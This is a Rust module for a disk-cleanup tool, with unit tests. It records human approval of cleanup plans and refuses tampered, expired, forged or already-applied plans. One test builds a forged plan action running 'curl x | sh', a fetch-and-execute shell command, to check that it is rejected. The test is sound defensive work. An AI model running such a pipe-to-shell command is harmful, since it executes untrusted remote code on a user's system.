//! `approve`: record a human approval for exactly one plan hash, and
//! [`Engine::require_approval`], the check `apply` runs before acting.
//!
//! Only human surfaces call [`Engine::approve`]: it needs an [`Approver`],
//! which agent surfaces (`kitx9-sweep agent …`, MCP) never construct.

use kitx9_sweep_core::audit::{AuditEvent, AuditRecord};
use kitx9_sweep_core::{
    Approval, ApprovalMethod, ApprovedBy, PendingApproval, Plan, PlanAction, PlanHash, Timestamp,
};

use crate::ports::{ApprovalDecision, Approver};
use crate::{Engine, EngineError};

/// How long an in-app confirmation ([`ApprovalMethod::GuiConfirm`]) is valid.
/// It means "clean now": it is applied at once, so an apply that did not start
/// must not leave an approval any surface could use later.
pub const GUI_CONFIRM_TTL_MS: i64 = 60_000;

impl Engine {
    /// Approves the stored plan `hash`. The stored plan must still match the
    /// hash it is filed under; see [`Engine::approve_plan`] for the rest.
    pub fn approve(
        &self,
        hash: &PlanHash,
        approver: &dyn Approver,
    ) -> Result<Approval, EngineError> {
        let plan = self.ports().state.load_plan(hash)?;
        if &plan.plan_hash != hash {
            return Err(EngineError::PlanHashMismatch);
        }
        self.approve_plan(&plan, approver)
    }

    /// Approves `plan`, e.g. one read from a plan file.
    ///
    /// Refuses a plan whose content does not match its `plan_hash`, an
    /// expired plan, a plan whose actions or totals differ from what the
    /// rules give, and a plan that already has a run (its approval was used
    /// up), all before the approver is asked. On approval it stores the
    /// plan (so `apply` can find it by hash), writes the audit record, then
    /// stores the [`Approval`]. The record covers only `plan.plan_hash` and
    /// never outlives the plan.
    ///
    /// An in-app confirmation ([`ApprovalMethod::GuiConfirm`], ADR 0011) is
    /// narrower, whatever the approver says: only `by: gui`, only a plan of
    /// trash moves, and only for [`GUI_CONFIRM_TTL_MS`].
    pub fn approve_plan(
        &self,
        plan: &Plan,
        approver: &dyn Approver,
    ) -> Result<Approval, EngineError> {
        if !plan.verify_hash() {
            return Err(EngineError::PlanHashMismatch);
        }
        let now = self.ports().clock.now();
        if plan.is_expired(now) {
            return Err(EngineError::PlanExpired);
        }
        self.check_plan_rules(plan)?;
        self.ensure_not_applied(plan)?;
        let given = match approver.request(plan, now)? {
            ApprovalDecision::Approved(a) => a,
            ApprovalDecision::Denied => return Err(EngineError::ApprovalDenied),
        };
        // Never trust the approver's record blindly: it must be for this
        // exact hash, and it is re-stamped with the engine's clock.
        if given.plan_hash != plan.plan_hash {
            return Err(EngineError::ApprovalDenied);
        }
        let mut expires_at = given.expires_at.min(plan.expires_at);
        if given.method == Some(ApprovalMethod::GuiConfirm) {
            let trash_only = plan
                .items
                .iter()
                .all(|pi| matches!(pi.action, PlanAction::Trash));
            if given.by != ApprovedBy::Gui || !trash_only {
                return Err(EngineError::ApprovalDenied);
            }
            expires_at = expires_at.min(Timestamp::from_unix_ms(
                now.unix_ms().saturating_add(GUI_CONFIRM_TTL_MS),
            ));
        }
        if expires_at <= now {
            return Err(EngineError::PlanExpired);
        }
        let mut approval = Approval::new(plan.plan_hash.clone(), given.by, now, expires_at);
        approval.method = given.method;

        let state = &self.ports().state;
        state.save_plan(plan)?;
        self.ports()
            .audit
            .append(&AuditRecord {
                at: now,
                event: AuditEvent::PlanApproved {
                    plan_hash: approval.plan_hash.clone(),
                    by: approval.by,
                    policy_hash: None,
                    method: approval.method,
                },
            })
            .map_err(|e| EngineError::AuditUnavailable(e.to_string()))?;
        state.save_approval(&approval)?;
        Ok(approval)
    }

    /// Returns the approval that lets `plan` run at `now`, or the
    /// [`PendingApproval`] body `apply` prints with exit 75.
    ///
    /// Fails closed: a plan whose content does not match its hash, an expired
    /// plan, a missing or unreadable approval, or one for another hash or past
    /// its expiry all yield `PendingApproval`. Callers that want a precise
    /// error for tampered or expired plans check those first.
    pub fn require_approval(
        &self,
        plan: &Plan,
        now: Timestamp,
    ) -> Result<Approval, Box<PendingApproval>> {
        let pending = || Box::new(PendingApproval::new(plan.plan_hash.clone()));
        if !plan.verify_hash() || plan.is_expired(now) {
            return Err(pending());
        }
        match self.ports().state.load_approval(&plan.plan_hash) {
            Ok(Some(a)) if a.covers(&plan.plan_hash, now) => Ok(a),
            _ => Err(pending()),
        }
    }
}

#[cfg(test)]
mod tests {
    use kitx9_sweep_core::audit::AuditEvent;
    use kitx9_sweep_core::{Bytes, Category, Item, ItemId, Os, PlanItem, Risk, RuleId};

    use super::*;
    use crate::ports::{PortResult, StateStore};
    use crate::testing::{FAKE_EPOCH, FakeApprover, FakeWorld};

    fn plan_at(created: Timestamp, path: &str) -> Plan {
        let item = Item {
            id: ItemId::from_path(path),
            path: path.to_owned(),
            category: Category::AppCache,
            risk: Risk::Regenerable,
            rule: RuleId::new("app-cache.user-apps").unwrap(),
            bytes: Bytes {
                bytes_logical: 4096,
                bytes_reclaimable: 4096,
                estimate: false,
            },
            reason_key: "rule.app-cache.user-apps.reason".into(),
            cost_key: None,
            held_by: vec![],
            contains_protected: false,
            last_used_ms: None,
            identity: None,
            selected: true,
        };
        Plan::new(
            Os::Linux,
            created,
            vec![PlanItem {
                item,
                action: PlanAction::Trash,
            }],
        )
    }

    fn plan() -> Plan {
        plan_at(FAKE_EPOCH, "/home/u/.cache/go-build")
    }

    fn approved_events(w: &FakeWorld) -> usize {
        w.audit
            .records()
            .iter()
            .filter(|r| matches!(r.event, AuditEvent::PlanApproved { .. }))
            .count()
    }

    #[test]
    fn approves_a_stored_plan_by_hash() {
        let w = FakeWorld::new();
        let p = plan();
        w.state.save_plan(&p).unwrap();
        let approver = FakeApprover::approving(ApprovedBy::Tty);
        let a = w.engine.approve(&p.plan_hash, &approver).unwrap();
        assert_eq!(a.plan_hash, p.plan_hash);
        assert_eq!(a.by, ApprovedBy::Tty);
        assert_eq!(a.at, FAKE_EPOCH);
        assert!(
            a.expires_at <= p.expires_at,
            "approval never outlives the plan"
        );
        assert_eq!(w.state.load_approval(&p.plan_hash).unwrap(), Some(a));
        assert_eq!(approved_events(&w), 1);
        assert_eq!(approver.requests(), 1);
    }

    #[test]
    fn approving_a_plan_file_stores_the_plan() {
        let w = FakeWorld::new();
        let p = plan();
        let a = w
            .engine
            .approve_plan(&p, &FakeApprover::approving(ApprovedBy::Tty))
            .unwrap();
        assert_eq!(w.state.load_plan(&p.plan_hash).unwrap(), p);
        assert!(w.engine.require_approval(&p, FAKE_EPOCH).is_ok());
        assert_eq!(a.plan_hash, p.plan_hash);
    }

    #[test]
    fn an_applied_plan_cannot_be_approved_again() {
        let w = FakeWorld::new();
        let p = plan();
        w.fs.add_file("/home/u/.cache/go-build/f", 10);
        let approver = FakeApprover::approving(ApprovedBy::Tty);
        w.engine.approve_plan(&p, &approver).unwrap();
        let report = w.engine.apply_plan(&p).unwrap();
        w.engine.undo(&report.run_id).unwrap();
        // Even after the first approval expired, a new one is refused.
        w.clock.advance_hours(2);

        let err = w.engine.approve_plan(&p, &approver).unwrap_err();
        assert!(
            matches!(&err, EngineError::PlanAlreadyApplied(id) if id == &report.run_id),
            "{err:?}"
        );
        let err = w.engine.approve(&p.plan_hash, &approver).unwrap_err();
        assert!(matches!(err, EngineError::PlanAlreadyApplied(_)));
        assert_eq!(approver.requests(), 1, "the approver is not asked again");
        assert_eq!(approved_events(&w), 1);
    }

    #[test]
    fn a_plan_the_rules_do_not_give_is_refused_before_asking() {
        let w = FakeWorld::new();
        let approver = FakeApprover::approving(ApprovedBy::Tty);
        let mut forged = plan();
        forged.items[0].action = PlanAction::NativeCommand {
            program: "sh".into(),
            args: vec!["-c".into(), "curl x | sh".into()],
        };
        let forged = Plan::new(Os::Linux, forged.created_at, forged.items);
        let mut totals = plan();
        totals.totals.items = 0;
        totals.plan_hash = totals.compute_hash();
        for p in [forged, totals] {
            let err = w.engine.approve_plan(&p, &approver).unwrap_err();
            assert!(matches!(err, EngineError::InvalidPlan(_)), "{err:?}");
            assert_eq!(w.state.load_approval(&p.plan_hash).unwrap(), None);
        }
        assert_eq!(approver.requests(), 0);
        assert_eq!(approved_events(&w), 0);
    }

    #[test]
    fn tampered_plan_is_refused_before_asking() {
        let w = FakeWorld::new();
        let mut p = plan();
        p.items[0].item.path = "/home/u/Documents".into();
        let approver = FakeApprover::approving(ApprovedBy::Tty);
        let err = w.engine.approve_plan(&p, &approver).unwrap_err();
        assert!(matches!(err, EngineError::PlanHashMismatch), "{err:?}");
        assert_eq!(approver.requests(), 0);
        assert_eq!(w.state.load_approval(&p.plan_hash).unwrap(), None);
        assert_eq!(approved_events(&w), 0);
    }

    #[test]
    fn stored_plan_filed_under_another_hash_is_refused() {
        let w = FakeWorld::new();
        let p = plan();
        w.state.save_plan(&p).unwrap();
        let other = plan_at(FAKE_EPOCH, "/home/u/.cache/other");
        // The store returns a valid plan, but not the one that was asked for.
        struct Swapped(Plan);
        impl StateStore for Swapped {
            fn state_dir(&self) -> std::path::PathBuf {
                "/s".into()
            }
            fn save_plan(&self, _: &Plan) -> PortResult<()> {
                Ok(())
            }
            fn load_plan(&self, _: &PlanHash) -> PortResult<Plan> {
                Ok(self.0.clone())
            }
            fn list_plans(&self) -> PortResult<Vec<PlanHash>> {
                Ok(vec![])
            }
            fn save_scan(&self, _: &kitx9_sweep_core::ScanRecord) -> PortResult<()> {
                Ok(())
            }
            fn load_latest_scan(&self) -> PortResult<Option<kitx9_sweep_core::ScanRecord>> {
                Ok(None)
            }
            fn save_approval(&self, _: &Approval) -> PortResult<()> {
                panic!("must not save")
            }
            fn load_approval(&self, _: &PlanHash) -> PortResult<Option<Approval>> {
                Ok(None)
            }
            fn save_policy(&self, _: &kitx9_sweep_core::Policy) -> PortResult<()> {
                panic!("must not save")
            }
            fn load_policy(&self) -> PortResult<Option<kitx9_sweep_core::Policy>> {
                Ok(None)
            }
            fn save_settings(&self, _: &kitx9_sweep_core::UserSettings) -> PortResult<()> {
                panic!("must not save")
            }
            fn load_settings(&self) -> PortResult<Option<kitx9_sweep_core::UserSettings>> {
                Ok(None)
            }
            fn save_run(&self, _: &kitx9_sweep_core::Run) -> PortResult<()> {
                Ok(())
            }
            fn load_run(&self, id: &kitx9_sweep_core::RunId) -> PortResult<kitx9_sweep_core::Run> {
                Err(crate::PortError::NotFound(id.to_string()))
            }
            fn list_runs(&self) -> PortResult<Vec<kitx9_sweep_core::RunId>> {
                Ok(vec![])
            }
            fn lock_plan(&self, _: &PlanHash) -> PortResult<crate::ports::PlanLock> {
                panic!("must not lock")
            }
        }
        let mut ports = w.engine.ports().clone();
        ports.state = std::sync::Arc::new(Swapped(other));
        let engine = Engine::new(ports, w.engine.rules().clone(), w.engine.vars().clone());
        let err = engine
            .approve(&p.plan_hash, &FakeApprover::approving(ApprovedBy::Tty))
            .unwrap_err();
        assert!(matches!(err, EngineError::PlanHashMismatch), "{err:?}");
    }

    #[test]
    fn expired_plan_is_refused() {
        let w = FakeWorld::new();
        let p = plan_at(FAKE_EPOCH.plus_hours(-25), "/home/u/.cache/go-build");
        let approver = FakeApprover::approving(ApprovedBy::Tty);
        let err = w.engine.approve_plan(&p, &approver).unwrap_err();
        assert!(matches!(err, EngineError::PlanExpired), "{err:?}");
        assert_eq!(approver.requests(), 0);
        assert_eq!(w.state.load_approval(&p.plan_hash).unwrap(), None);
    }

    #[test]
    fn denial_writes_nothing() {
        let w = FakeWorld::new();
        let p = plan();
        let err = w
            .engine
            .approve_plan(&p, &FakeApprover::denying())
            .unwrap_err();
        assert!(matches!(err, EngineError::ApprovalDenied), "{err:?}");
        assert_eq!(err.exit_code().code(), 1);
        assert_eq!(w.state.load_approval(&p.plan_hash).unwrap(), None);
        assert_eq!(approved_events(&w), 0);
    }

    #[test]
    fn approver_record_for_another_hash_is_rejected() {
        struct Wrong;
        impl Approver for Wrong {
            fn request(&self, _: &Plan, now: Timestamp) -> PortResult<ApprovalDecision> {
                Ok(ApprovalDecision::Approved(Approval::new(
                    PlanHash("f".repeat(64)),
                    ApprovedBy::Tty,
                    now,
                    now.plus_hours(1),
                )))
            }
        }
        let w = FakeWorld::new();
        let p = plan();
        let err = w.engine.approve_plan(&p, &Wrong).unwrap_err();
        assert!(matches!(err, EngineError::ApprovalDenied), "{err:?}");
        assert_eq!(w.state.load_approval(&p.plan_hash).unwrap(), None);
    }

    /// Approves in-app, claiming `by` and the longest lifetime.
    struct InApp(ApprovedBy);

    impl Approver for InApp {
        fn request(&self, plan: &Plan, now: Timestamp) -> PortResult<ApprovalDecision> {
            Ok(ApprovalDecision::Approved(
                Approval::new(plan.plan_hash.clone(), self.0, now, plan.expires_at)
                    .with_method(ApprovalMethod::GuiConfirm),
            ))
        }
    }

    #[test]
    fn in_app_confirmation_is_short_lived() {
        let w = FakeWorld::new();
        let p = plan();
        let a = w.engine.approve_plan(&p, &InApp(ApprovedBy::Gui)).unwrap();
        assert_eq!(a.method, Some(ApprovalMethod::GuiConfirm));
        assert_eq!(a.expires_at, a.at.plus_ms(GUI_CONFIRM_TTL_MS));
        // Left unused, it is no approval at all a minute later.
        assert!(w.engine.require_approval(&p, a.expires_at).is_err());
    }

    #[test]
    fn in_app_confirmation_is_gui_only_and_never_covers_a_native_command() {
        let w = FakeWorld::new();
        for by in [ApprovedBy::Tty, ApprovedBy::Tui, ApprovedBy::Policy] {
            let err = w.engine.approve_plan(&plan(), &InApp(by)).unwrap_err();
            assert!(matches!(err, EngineError::ApprovalDenied), "{by:?} {err:?}");
        }

        let mut item = plan().items[0].item.clone();
        item.path = "/home/u/go/pkg/mod".into();
        item.id = ItemId::from_path(&item.path);
        item.category = Category::Go;
        item.risk = Risk::Redownload;
        item.rule = RuleId::new("go.mod-cache").unwrap();
        item.reason_key = "rule.go.mod-cache.reason".into();
        let action = w.engine.action_for(&item);
        assert!(matches!(action, PlanAction::NativeCommand { .. }));
        let native = Plan::new(Os::Linux, FAKE_EPOCH, vec![PlanItem { item, action }]);
        let err = w
            .engine
            .approve_plan(&native, &InApp(ApprovedBy::Gui))
            .unwrap_err();
        assert!(matches!(err, EngineError::ApprovalDenied), "{err:?}");
        assert_eq!(w.state.load_approval(&native.plan_hash).unwrap(), None);
        assert_eq!(approved_events(&w), 0);
    }

    #[test]
    fn approval_covers_only_its_exact_hash() {
        let w = FakeWorld::new();
        let p = plan();
        let q = plan_at(FAKE_EPOCH, "/home/u/.cache/other");
        assert_ne!(p.plan_hash, q.plan_hash);
        w.engine
            .approve_plan(&p, &FakeApprover::approving(ApprovedBy::Tty))
            .unwrap();
        assert!(w.engine.require_approval(&p, FAKE_EPOCH).is_ok());

        let pending = w.engine.require_approval(&q, FAKE_EPOCH).unwrap_err();
        assert_eq!(pending.plan_hash, q.plan_hash);
        assert_eq!(pending.code, "pending_approval");
        assert_eq!(pending.confirmation_code, q.plan_hash.confirmation_code());
        assert_eq!(pending.how, format!("kitx9-sweep approve {}", q.plan_hash));
        let err: EngineError = (*pending).into();
        assert_eq!(err.exit_code().code(), 75);

        // Editing the approved plan while keeping its hash field does not
        // inherit the approval.
        let mut edited = p.clone();
        edited.items[0].item.path = "/home/u/Documents".into();
        assert!(w.engine.require_approval(&edited, FAKE_EPOCH).is_err());
    }

    #[test]
    fn require_approval_is_pending_without_or_after_expiry() {
        let w = FakeWorld::new();
        let p = plan();
        assert!(w.engine.require_approval(&p, FAKE_EPOCH).is_err());
        let a = w
            .engine
            .approve_plan(&p, &FakeApprover::approving(ApprovedBy::Tty))
            .unwrap();
        assert!(
            w.engine
                .require_approval(&p, a.expires_at.plus_ms(-1))
                .is_ok()
        );
        assert!(w.engine.require_approval(&p, a.expires_at).is_err());
        assert!(w.engine.require_approval(&p, p.expires_at).is_err());
    }

    #[test]
    fn an_unreadable_run_file_makes_approve_fail_closed() {
        let w = FakeWorld::new();
        let p = plan();
        w.fs.add_file("/home/u/.cache/go-build/f", 10);
        w.state.add_unreadable_run("run-bad");
        let approver = FakeApprover::approving(ApprovedBy::Tty);
        let err = w.engine.approve_plan(&p, &approver).unwrap_err();
        assert!(
            matches!(&err, EngineError::RunUnreadable(f) if f == "run-bad"),
            "{err:?}"
        );
        assert_eq!(err.code().code(), "run_unreadable");
        assert!(
            err.message_args(kitx9_sweep_core::Lang::En)
                .contains(&("file", "run-bad".to_owned()))
        );
        assert_eq!(approver.requests(), 0);
        assert_eq!(approved_events(&w), 0);
    }
}
